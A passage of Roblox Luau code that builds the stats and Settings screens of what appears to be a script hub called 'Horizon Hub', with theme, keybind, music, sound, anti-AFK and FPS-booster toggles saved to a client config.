		ExecutedDesc.Position = UDim2.new(0, 16, 1, -65)
		ExecutedDesc.Font = Enum.Font.GothamSemibold
		ExecutedDesc.TextSize = 11
		ExecutedDesc.TextColor3 = activeTheme.MutedText
		ExecutedDesc.TextWrapped = true
		ExecutedDesc.TextXAlignment = Enum.TextXAlignment.Left
		ExecutedDesc.TextYAlignment = Enum.TextYAlignment.Top
		ExecutedDesc.BackgroundTransparency = 1
		ExecutedDesc.Parent = ExecutedCard

		local TotalScriptsCard = Instance.new("Frame")
		TotalScriptsCard.BackgroundColor3 = activeTheme.Card
		TotalScriptsCard.BorderSizePixel = 0
		TotalScriptsCard.Parent = ContentContainer
		Instance.new("UICorner", TotalScriptsCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(TotalScriptsCard)

		local TotalScriptsTitle = Instance.new("TextLabel")
		TotalScriptsTitle.Text = "TOTAL SCRIPTS AVAILABLE"
		TotalScriptsTitle.Size = UDim2.new(1, -32, 0, 20)
		TotalScriptsTitle.Position = UDim2.new(0, 16, 0, 14)
		TotalScriptsTitle.Font = Enum.Font.GothamBold
		TotalScriptsTitle.TextSize = 10
		TotalScriptsTitle.TextColor3 = activeTheme.MutedText
		TotalScriptsTitle.TextXAlignment = Enum.TextXAlignment.Left
		TotalScriptsTitle.BackgroundTransparency = 1
		TotalScriptsTitle.Parent = TotalScriptsCard

		local TotalCounterLabel = Instance.new("TextLabel")
		TotalCounterLabel.Text = tostring(#MyCustomScripts)
		TotalCounterLabel.Size = UDim2.new(1, -32, 0, 70)
		TotalCounterLabel.Position = UDim2.new(0, 16, 0, 40)
		TotalCounterLabel.Font = Enum.Font.GothamBold
		TotalCounterLabel.TextSize = 58
		TotalCounterLabel.TextColor3 = GetAccentColor()
		TotalCounterLabel.TextXAlignment = Enum.TextXAlignment.Left
		TotalCounterLabel.BackgroundTransparency = 1
		TotalCounterLabel.Parent = TotalScriptsCard

		local TotalScriptsDesc = Instance.new("TextLabel")
		TotalScriptsDesc.Text = "The total amount of organized custom tools and scripts loaded inside Horizon Hub."
		TotalScriptsDesc.Size = UDim2.new(1, -32, 0, 50)
		TotalScriptsDesc.Position = UDim2.new(0, 16, 1, -65)
		TotalScriptsDesc.Font = Enum.Font.GothamSemibold
		TotalScriptsDesc.TextSize = 11
		TotalScriptsDesc.TextColor3 = activeTheme.MutedText
		TotalScriptsDesc.TextWrapped = true
		TotalScriptsDesc.TextXAlignment = Enum.TextXAlignment.Left
		TotalScriptsDesc.TextYAlignment = Enum.TextYAlignment.Top
		TotalScriptsDesc.BackgroundTransparency = 1
		TotalScriptsDesc.Parent = TotalScriptsCard

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
		return
	end

	if CurrentCategory == "Settings" then
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local ThemeCard = Instance.new("Frame")
		ThemeCard.BackgroundColor3 = activeTheme.Card
		ThemeCard.BorderSizePixel = 0
		ThemeCard.ClipsDescendants = true
		ThemeCard.Parent = ContentContainer
		Instance.new("UICorner", ThemeCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ThemeCard)

		local ThemeCardTitle = Instance.new("TextLabel")
		ThemeCardTitle.Text = "THEMES"
		ThemeCardTitle.Size = UDim2.new(1, -28, 0, 20)
		ThemeCardTitle.Position = UDim2.new(0, 14, 0, 14)
		ThemeCardTitle.Font = Enum.Font.GothamBold
		ThemeCardTitle.TextSize = 10
		ThemeCardTitle.TextColor3 = activeTheme.MutedText
		ThemeCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		ThemeCardTitle.BackgroundTransparency = 1
		ThemeCardTitle.Parent = ThemeCard

		local ActiveThemeBar = Instance.new("TextButton")
		ActiveThemeBar.Name = "ActiveThemeBar"
		ActiveThemeBar.Size = UDim2.new(1, -28, 0, 36)
		ActiveThemeBar.Position = UDim2.new(0, 14, 0, 38)
		ActiveThemeBar.Font = Enum.Font.GothamSemibold
		ActiveThemeBar.TextSize = 12
		ActiveThemeBar.Text = "  " .. CurrentTheme
		ActiveThemeBar.TextColor3 = activeTheme.Text
		ActiveThemeBar.BackgroundColor3 = activeTheme.Background
		ActiveThemeBar.TextXAlignment = Enum.TextXAlignment.Left
		ActiveThemeBar.ZIndex = 8
		ActiveThemeBar.Parent = ThemeCard
		Instance.new("UICorner", ActiveThemeBar).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(ActiveThemeBar, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local DropdownArrow = Instance.new("TextLabel")
		DropdownArrow.Size = UDim2.new(0, 30, 1, 0)
		DropdownArrow.Position = UDim2.new(1, -30, 0, 0)
		DropdownArrow.Font = Enum.Font.GothamBold
		DropdownArrow.TextSize = 10
		DropdownArrow.Text = DropdownExpanded and "▲" or "▼"
		DropdownArrow.TextColor3 = activeTheme.MutedText
		DropdownArrow.BackgroundTransparency = 1
		DropdownArrow.ZIndex = 9
		DropdownArrow.Parent = ActiveThemeBar

		local ThemeScroll = Instance.new("ScrollingFrame")
		ThemeScroll.Size = UDim2.new(1, -28, 0, DropdownExpanded and 115 or 0)
		ThemeScroll.Position = UDim2.new(0, 14, 0, 80)
		ThemeScroll.BackgroundTransparency = 1
		ThemeScroll.BorderSizePixel = 0
		ThemeScroll.ScrollBarThickness = 3
		ThemeScroll.ScrollBarImageColor3 = activeTheme.MutedText
		ThemeScroll.ZIndex = 12
		ThemeScroll.ClipsDescendants = true
		ThemeScroll.Parent = ThemeCard

		local ThemeListLayout = Instance.new("UIListLayout")
		ThemeListLayout.Padding = UDim.new(0, 4)
		ThemeListLayout.SortOrder = Enum.SortOrder.Name
		ThemeListLayout.Parent = ThemeScroll

		for themeName, config in pairs(Themes) do
			local TBtn = Instance.new("TextButton")
			TBtn.Name = themeName
			TBtn.Text = "  " .. themeName
			TBtn.Size = UDim2.new(1, -6, 0, 30)
			TBtn.Font = Enum.Font.GothamSemibold
			TBtn.TextSize = 11
			TBtn.TextColor3 = config.Text
			TBtn.BackgroundColor3 = config.Background
			TBtn.ZIndex = 13
			TBtn.TextXAlignment = Enum.TextXAlignment.Left
			TBtn.Parent = ThemeScroll
			Instance.new("UICorner", TBtn).CornerRadius = UDim.new(0, 5)

			local Indicator = Instance.new("Frame")
			Indicator.Size = UDim2.new(0, 3, 1, 0)
			Indicator.BackgroundColor3 = config.IsRainbow and RainbowColor or config.Accent
			Indicator.BorderSizePixel = 0
			Indicator.Parent = TBtn
			Instance.new("UICorner", Indicator).CornerRadius = UDim.new(0, 2)

			TBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				CurrentTheme = themeName
				ClientConfig.Theme = themeName
				SaveCurrentSettings()
				ApplyColorThemeScheme()
				RenderScriptsViewEngine("")
			end)
		end
		ThemeScroll.CanvasSize = UDim2.new(0, 0, 0, ThemeListLayout.AbsoluteContentSize.Y + 4)

		ActiveThemeBar.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			DropdownExpanded = not DropdownExpanded
			DropdownArrow.Text = DropdownExpanded and "▲" or "▼"
			ThemeCard.ClipsDescendants = not DropdownExpanded
			TweenService:Create(ThemeScroll, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(1, -28, 0, DropdownExpanded and 115 or 0)}):Play()
		end)

		local BindCard = Instance.new("Frame")
		BindCard.BackgroundColor3 = activeTheme.Card
		BindCard.BorderSizePixel = 0
		BindCard.Parent = ContentContainer
		Instance.new("UICorner", BindCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(BindCard)

		local BindCardTitle = Instance.new("TextLabel")
		BindCardTitle.Text = "OPEN GUI KEYBIND"
		BindCardTitle.Size = UDim2.new(1, -28, 0, 20)
		BindCardTitle.Position = UDim2.new(0, 14, 0, 14)
		BindCardTitle.Font = Enum.Font.GothamBold
		BindCardTitle.TextSize = 10
		BindCardTitle.TextColor3 = activeTheme.MutedText
		BindCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		BindCardTitle.BackgroundTransparency = 1
		BindCardTitle.Parent = BindCard

		local BindButton = Instance.new("TextButton")
		BindButton.Size = UDim2.new(1, -28, 0, 36)
		BindButton.Position = UDim2.new(0, 14, 0, 38)
		BindButton.Font = Enum.Font.GothamSemibold
		BindButton.TextSize = 12
		BindButton.Text = ListeningForBind and "[Press Any Key...]" or "[" .. ClientConfig.ToggleKey .. "]"
		BindButton.TextColor3 = activeTheme.Text
		BindButton.BackgroundColor3 = activeTheme.Background
		BindButton.Parent = BindCard
		Instance.new("UICorner", BindButton).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(BindButton, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local BindDescLabel = Instance.new("TextLabel")
		BindDescLabel.Text = "Click the button above then press any key to set it as an open/close GUI keybind."
		BindDescLabel.Size = UDim2.new(1, -28, 0, 60)
		BindDescLabel.Position = UDim2.new(0, 14, 0, 84)
		BindDescLabel.Font = Enum.Font.GothamSemibold
		BindDescLabel.TextSize = 11
		BindDescLabel.TextColor3 = activeTheme.MutedText
		BindDescLabel.TextWrapped = true
		BindDescLabel.TextXAlignment = Enum.TextXAlignment.Left
		BindDescLabel.TextYAlignment = Enum.TextYAlignment.Top
		BindDescLabel.BackgroundTransparency = 1
		BindDescLabel.Parent = BindCard

		BindButton.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ListeningForBind = true
			BindButton.Text = "[Press Any Key...]"
		end)

		local MouseBindCard = Instance.new("Frame")
		MouseBindCard.BackgroundColor3 = activeTheme.Card
		MouseBindCard.BorderSizePixel = 0
		MouseBindCard.Parent = ContentContainer
		Instance.new("UICorner", MouseBindCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(MouseBindCard)

		local MouseBindCardTitle = Instance.new("TextLabel")
		MouseBindCardTitle.Text = "MOUSE UNLOCK KEYBIND"
		MouseBindCardTitle.Size = UDim2.new(1, -28, 0, 20)
		MouseBindCardTitle.Position = UDim2.new(0, 14, 0, 14)
		MouseBindCardTitle.Font = Enum.Font.GothamBold
		MouseBindCardTitle.TextSize = 10
		MouseBindCardTitle.TextColor3 = activeTheme.MutedText
		MouseBindCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		MouseBindCardTitle.BackgroundTransparency = 1
		MouseBindCardTitle.Parent = MouseBindCard

		local MouseBindButton = Instance.new("TextButton")
		MouseBindButton.Size = UDim2.new(1, -28, 0, 36)
		MouseBindButton.Position = UDim2.new(0, 14, 0, 38)
		MouseBindButton.Font = Enum.Font.GothamSemibold
		MouseBindButton.TextSize = 12
		MouseBindButton.Text = ListeningForMouseBind and "[Press Any Key...]" or "[" .. ClientConfig.UnlockMouseKey .. "]"
		MouseBindButton.TextColor3 = activeTheme.Text
		MouseBindButton.BackgroundColor3 = activeTheme.Background
		MouseBindButton.Parent = MouseBindCard
		Instance.new("UICorner", MouseBindButton).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(MouseBindButton, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local MouseBindDesc = Instance.new("TextLabel")
		MouseBindDesc.Text = "Toggle this key to force unlock your mouse in first-person lock games."
		MouseBindDesc.Size = UDim2.new(1, -28, 0, 60)
		MouseBindDesc.Position = UDim2.new(0, 14, 0, 84)
		MouseBindDesc.Font = Enum.Font.GothamSemibold
		MouseBindDesc.TextSize = 11
		MouseBindDesc.TextColor3 = activeTheme.MutedText
		MouseBindDesc.TextWrapped = true
		MouseBindDesc.TextXAlignment = Enum.TextXAlignment.Left
		MouseBindDesc.TextYAlignment = Enum.TextYAlignment.Top
		MouseBindDesc.BackgroundTransparency = 1
		MouseBindDesc.Parent = MouseBindCard

		MouseBindButton.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ListeningForMouseBind = true
			MouseBindButton.Text = "[Press Any Key...]"
		end)

		local SpecsCard = Instance.new("Frame")
		SpecsCard.BackgroundColor3 = activeTheme.Card
		SpecsCard.BorderSizePixel = 0
		SpecsCard.Parent = ContentContainer
		Instance.new("UICorner", SpecsCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(SpecsCard)

		local SpecsCardTitle = Instance.new("TextLabel")
		SpecsCardTitle.Text = "PERFORMANCE"
		SpecsCardTitle.Size = UDim2.new(1, -28, 0, 20)
		SpecsCardTitle.Position = UDim2.new(0, 14, 0, 14)
		SpecsCardTitle.Font = Enum.Font.GothamBold
		SpecsCardTitle.TextSize = 10
		SpecsCardTitle.TextColor3 = activeTheme.MutedText
		SpecsCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		SpecsCardTitle.BackgroundTransparency = 1
		SpecsCardTitle.Parent = SpecsCard

		local StatsToggleSwitch = Instance.new("TextButton")
		StatsToggleSwitch.Text = "" 
		StatsToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		StatsToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		StatsToggleSwitch.BackgroundColor3 = ClientConfig.ShowStats and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		StatsToggleSwitch.Parent = SpecsCard
		Instance.new("UICorner", StatsToggleSwitch).CornerRadius = UDim.new(1, 0)

		local StatsToggleKnob = Instance.new("Frame")
		StatsToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		StatsToggleKnob.Position = ClientConfig.ShowStats and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		StatsToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		StatsToggleKnob.Parent = StatsToggleSwitch
		Instance.new("UICorner", StatsToggleKnob).CornerRadius = UDim.new(1, 0)

		local ToggleDescLabel = Instance.new("TextLabel")
		ToggleDescLabel.Text = "Show or hide your ping and fps."
		ToggleDescLabel.Size = UDim2.new(1, -80, 0, 60)
		ToggleDescLabel.Position = UDim2.new(0, 14, 0, 84)
		ToggleDescLabel.Font = Enum.Font.GothamSemibold
		ToggleDescLabel.TextSize = 11
		ToggleDescLabel.TextColor3 = activeTheme.MutedText
		ToggleDescLabel.TextWrapped = true
		ToggleDescLabel.TextXAlignment = Enum.TextXAlignment.Left
		ToggleDescLabel.TextYAlignment = Enum.TextYAlignment.Top
		ToggleDescLabel.BackgroundTransparency = 1
		ToggleDescLabel.Parent = SpecsCard

		StatsToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowStats = not ClientConfig.ShowStats
			SaveCurrentSettings()
			StatsToggleSwitch.BackgroundColor3 = ClientConfig.ShowStats and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(StatsToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.ShowStats and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			StatsFrame.Visible = ClientConfig.ShowStats
		end)
		
		local ServerCard = Instance.new("Frame")
		ServerCard.BackgroundColor3 = activeTheme.Card
		ServerCard.BorderSizePixel = 0
		ServerCard.Parent = ContentContainer
		Instance.new("UICorner", ServerCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ServerCard)

		local ServerCardTitle = Instance.new("TextLabel")
		ServerCardTitle.Text = "SERVER CONTROLS (TOP BAR)"
		ServerCardTitle.Size = UDim2.new(1, -28, 0, 20)
		ServerCardTitle.Position = UDim2.new(0, 14, 0, 14)
		ServerCardTitle.Font = Enum.Font.GothamBold
		ServerCardTitle.TextSize = 10
		ServerCardTitle.TextColor3 = activeTheme.MutedText
		ServerCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		ServerCardTitle.BackgroundTransparency = 1
		ServerCardTitle.Parent = ServerCard

		local ServerToggleSwitch = Instance.new("TextButton")
		ServerToggleSwitch.Text = "" 
		ServerToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		ServerToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		ServerToggleSwitch.BackgroundColor3 = ClientConfig.ShowServerControls and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		ServerToggleSwitch.Parent = ServerCard
		Instance.new("UICorner", ServerToggleSwitch).CornerRadius = UDim.new(1, 0)

		local ServerToggleKnob = Instance.new("Frame")
		ServerToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		ServerToggleKnob.Position = ClientConfig.ShowServerControls and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		ServerToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		ServerToggleKnob.Parent = ServerToggleSwitch
		Instance.new("UICorner", ServerToggleKnob).CornerRadius = UDim.new(1, 0)
		
		ServerToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowServerControls = not ClientConfig.ShowServerControls
			SaveCurrentSettings()
			ServerToggleSwitch.BackgroundColor3 = ClientConfig.ShowServerControls and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(ServerToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.ShowServerControls and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			ServerControlsFrame.Visible = ClientConfig.ShowServerControls
		end)

		local ServerDesc = Instance.new("TextLabel")
		ServerDesc.Text = "Show or hide the quick Rejoin and Server Hop buttons in the top navigation bar."
		ServerDesc.Size = UDim2.new(1, -80, 0, 60)
		ServerDesc.Position = UDim2.new(0, 14, 0, 84)
		ServerDesc.Font = Enum.Font.GothamSemibold
		ServerDesc.TextSize = 11
		ServerDesc.TextColor3 = activeTheme.MutedText
		ServerDesc.TextWrapped = true
		ServerDesc.TextXAlignment = Enum.TextXAlignment.Left
		ServerDesc.TextYAlignment = Enum.TextYAlignment.Top
		ServerDesc.BackgroundTransparency = 1
		ServerDesc.Parent = ServerCard

		local MusicCard = Instance.new("Frame")
		MusicCard.BackgroundColor3 = activeTheme.Card
		MusicCard.BorderSizePixel = 0
		MusicCard.Parent = ContentContainer
		Instance.new("UICorner", MusicCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(MusicCard)

		local MusicCardTitle = Instance.new("TextLabel")
		MusicCardTitle.Text = "BACKGROUND MUSIC"
		MusicCardTitle.Size = UDim2.new(1, -28, 0, 20)
		MusicCardTitle.Position = UDim2.new(0, 14, 0, 14)
		MusicCardTitle.Font = Enum.Font.GothamBold
		MusicCardTitle.TextSize = 10
		MusicCardTitle.TextColor3 = activeTheme.MutedText
		MusicCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		MusicCardTitle.BackgroundTransparency = 1
		MusicCardTitle.Parent = MusicCard

		local MusicToggleSwitch = Instance.new("TextButton")
		MusicToggleSwitch.Text = "" 
		MusicToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		MusicToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		MusicToggleSwitch.BackgroundColor3 = ClientConfig.PlayMusic and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		MusicToggleSwitch.Parent = MusicCard
		Instance.new("UICorner", MusicToggleSwitch).CornerRadius = UDim.new(1, 0)

		local MusicToggleKnob = Instance.new("Frame")
		MusicToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		MusicToggleKnob.Position = ClientConfig.PlayMusic and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		MusicToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		MusicToggleKnob.Parent = MusicToggleSwitch
		Instance.new("UICorner", MusicToggleKnob).CornerRadius = UDim.new(1, 0)
		
		MusicToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.PlayMusic = not ClientConfig.PlayMusic
			SaveCurrentSettings()
			MusicToggleSwitch.BackgroundColor3 = ClientConfig.PlayMusic and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(MusicToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.PlayMusic and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			UpdateMusicState()
		end)

		local MusicDesc = Instance.new("TextLabel")
		MusicDesc.Text = "Enable or disable the hub's relaxing background music."
		MusicDesc.Size = UDim2.new(1, -80, 0, 60)
		MusicDesc.Position = UDim2.new(0, 14, 0, 84)
		MusicDesc.Font = Enum.Font.GothamSemibold
		MusicDesc.TextSize = 11
		MusicDesc.TextColor3 = activeTheme.MutedText
		MusicDesc.TextWrapped = true
		MusicDesc.TextXAlignment = Enum.TextXAlignment.Left
		MusicDesc.TextYAlignment = Enum.TextYAlignment.Top
		MusicDesc.BackgroundTransparency = 1
		MusicDesc.Parent = MusicCard

		local function makeSoundToggle(title, key, desc)
			local card = Instance.new("Frame")
			card.BackgroundColor3 = activeTheme.Card
			card.BorderSizePixel = 0
			card.Parent = ContentContainer
			Instance.new("UICorner", card).CornerRadius = UDim.new(0, 12)
			AnimateCardEntrance(card)

			local t = Instance.new("TextLabel")
			t.Text = title
			t.Size = UDim2.new(1, -90, 0, 20)
			t.Position = UDim2.new(0, 14, 0, 14)
			t.Font = Enum.Font.GothamBold
			t.TextSize = 10
			t.TextColor3 = activeTheme.MutedText
			t.TextXAlignment = Enum.TextXAlignment.Left
			t.BackgroundTransparency = 1
			t.Parent = card

			local sw = Instance.new("TextButton")
			sw.Text = ""
			sw.Size = UDim2.new(0, 50, 0, 26)
			sw.Position = UDim2.new(1, -64, 0, 38)
			sw.BackgroundColor3 = ClientConfig[key] and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			sw.Parent = card
			Instance.new("UICorner", sw).CornerRadius = UDim.new(1, 0)

			local knob = Instance.new("Frame")
			knob.Size = UDim2.new(0, 22, 0, 22)
			knob.Position = ClientConfig[key] and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			knob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			knob.Parent = sw
			Instance.new("UICorner", knob).CornerRadius = UDim.new(1, 0)

			sw.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				ClientConfig[key] = not ClientConfig[key]
				SaveCurrentSettings()
				sw.BackgroundColor3 = ClientConfig[key] and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
				TweenService:Create(knob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
					Position = ClientConfig[key] and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
				}):Play()
				if key == "PlayMusic" then UpdateMusicState() end
			end)

			local d = Instance.new("TextLabel")
			d.Text = desc
			d.Size = UDim2.new(1, -80, 0, 50)
			d.Position = UDim2.new(0, 14, 0, 84)
			d.Font = Enum.Font.GothamSemibold
			d.TextSize = 11
			d.TextColor3 = activeTheme.MutedText
			d.TextWrapped = true
			d.TextXAlignment = Enum.TextXAlignment.Left
			d.TextYAlignment = Enum.TextYAlignment.Top
			d.BackgroundTransparency = 1
			d.Parent = card
		end

		makeSoundToggle("CLICK SOUNDS", "SoundClicks", "UI click sounds when pressing buttons.")
		makeSoundToggle("INTRO SOUND", "SoundIntro", "Plays the intro sound when Horizon opens.")


		local AntiAFKCard = Instance.new("Frame")
		AntiAFKCard.BackgroundColor3 = activeTheme.Card
		AntiAFKCard.BorderSizePixel = 0
		AntiAFKCard.Parent = ContentContainer
		Instance.new("UICorner", AntiAFKCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(AntiAFKCard)

		local AntiAFKCardTitle = Instance.new("TextLabel")
		AntiAFKCardTitle.Text = "ANTI-AFK"
		AntiAFKCardTitle.Size = UDim2.new(1, -28, 0, 20)
		AntiAFKCardTitle.Position = UDim2.new(0, 14, 0, 14)
		AntiAFKCardTitle.Font = Enum.Font.GothamBold
		AntiAFKCardTitle.TextSize = 10
		AntiAFKCardTitle.TextColor3 = activeTheme.MutedText
		AntiAFKCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		AntiAFKCardTitle.BackgroundTransparency = 1
		AntiAFKCardTitle.Parent = AntiAFKCard

		local AntiAFKToggleSwitch = Instance.new("TextButton")
		AntiAFKToggleSwitch.Text = "" 
		AntiAFKToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		AntiAFKToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		AntiAFKToggleSwitch.BackgroundColor3 = ClientConfig.AntiAFK and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		AntiAFKToggleSwitch.Parent = AntiAFKCard
		Instance.new("UICorner", AntiAFKToggleSwitch).CornerRadius = UDim.new(1, 0)

		local AntiAFKToggleKnob = Instance.new("Frame")
		AntiAFKToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		AntiAFKToggleKnob.Position = ClientConfig.AntiAFK and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		AntiAFKToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		AntiAFKToggleKnob.Parent = AntiAFKToggleSwitch
		Instance.new("UICorner", AntiAFKToggleKnob).CornerRadius = UDim.new(1, 0)

		local AntiAFKDesc = Instance.new("TextLabel")
		AntiAFKDesc.Text = "Prevent being kicked for inactivity by simulating movement."
		AntiAFKDesc.Size = UDim2.new(1, -80, 0, 60)
		AntiAFKDesc.Position = UDim2.new(0, 14, 0, 84)
		AntiAFKDesc.Font = Enum.Font.GothamSemibold
		AntiAFKDesc.TextSize = 11
		AntiAFKDesc.TextColor3 = activeTheme.MutedText
		AntiAFKDesc.TextWrapped = true
		AntiAFKDesc.TextXAlignment = Enum.TextXAlignment.Left
		AntiAFKDesc.TextYAlignment = Enum.TextYAlignment.Top
		AntiAFKDesc.BackgroundTransparency = 1
		AntiAFKDesc.Parent = AntiAFKCard

		AntiAFKToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.AntiAFK = not ClientConfig.AntiAFK
			SaveCurrentSettings()
			AntiAFKToggleSwitch.BackgroundColor3 = ClientConfig.AntiAFK and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(AntiAFKToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.AntiAFK and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
		end)

		local FpsBoostCard = Instance.new("Frame")
		FpsBoostCard.BackgroundColor3 = activeTheme.Card
		FpsBoostCard.BorderSizePixel = 0
		FpsBoostCard.Parent = ContentContainer
		Instance.new("UICorner", FpsBoostCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(FpsBoostCard)

		local FpsBoostTitle = Instance.new("TextLabel")
		FpsBoostTitle.Text = "FPS BOOSTER"
		FpsBoostTitle.Size = UDim2.new(1, -90, 0, 20)
		FpsBoostTitle.Position = UDim2.new(0, 14, 0, 14)
		FpsBoostTitle.Font = Enum.Font.GothamBold
		FpsBoostTitle.TextSize = 10
		FpsBoostTitle.TextColor3 = activeTheme.MutedText
		FpsBoostTitle.TextXAlignment = Enum.TextXAlignment.Left
		FpsBoostTitle.BackgroundTransparency = 1
		FpsBoostTitle.Parent = FpsBoostCard

		local FpsToggleSwitch = Instance.new("TextButton")
		FpsToggleSwitch.Text = ""
		FpsToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		FpsToggleSwitch.Position = UDim2.new(1, -64, 0, 12)
		FpsToggleSwitch.BackgroundColor3 = ClientConfig.FpsBoostEnabled and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		FpsToggleSwitch.Parent = FpsBoostCard
		Instance.new("UICorner", FpsToggleSwitch).CornerRadius = UDim.new(1, 0)

		local FpsToggleKnob = Instance.new("Frame")
		FpsToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		FpsToggleKnob.Position = ClientConfig.FpsBoostEnabled and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		FpsToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		FpsToggleKnob.Parent = FpsToggleSwitch
		Instance.new("UICorner", FpsToggleKnob).CornerRadius = UDim.new(1, 0)

		FpsToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.FpsBoostEnabled = not ClientConfig.FpsBoostEnabled
			SaveCurrentSettings()
			FpsToggleSwitch.BackgroundColor3 = ClientConfig.FpsBoostEnabled and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(FpsToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {
				Position = ClientConfig.FpsBoostEnabled and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
			}):Play()
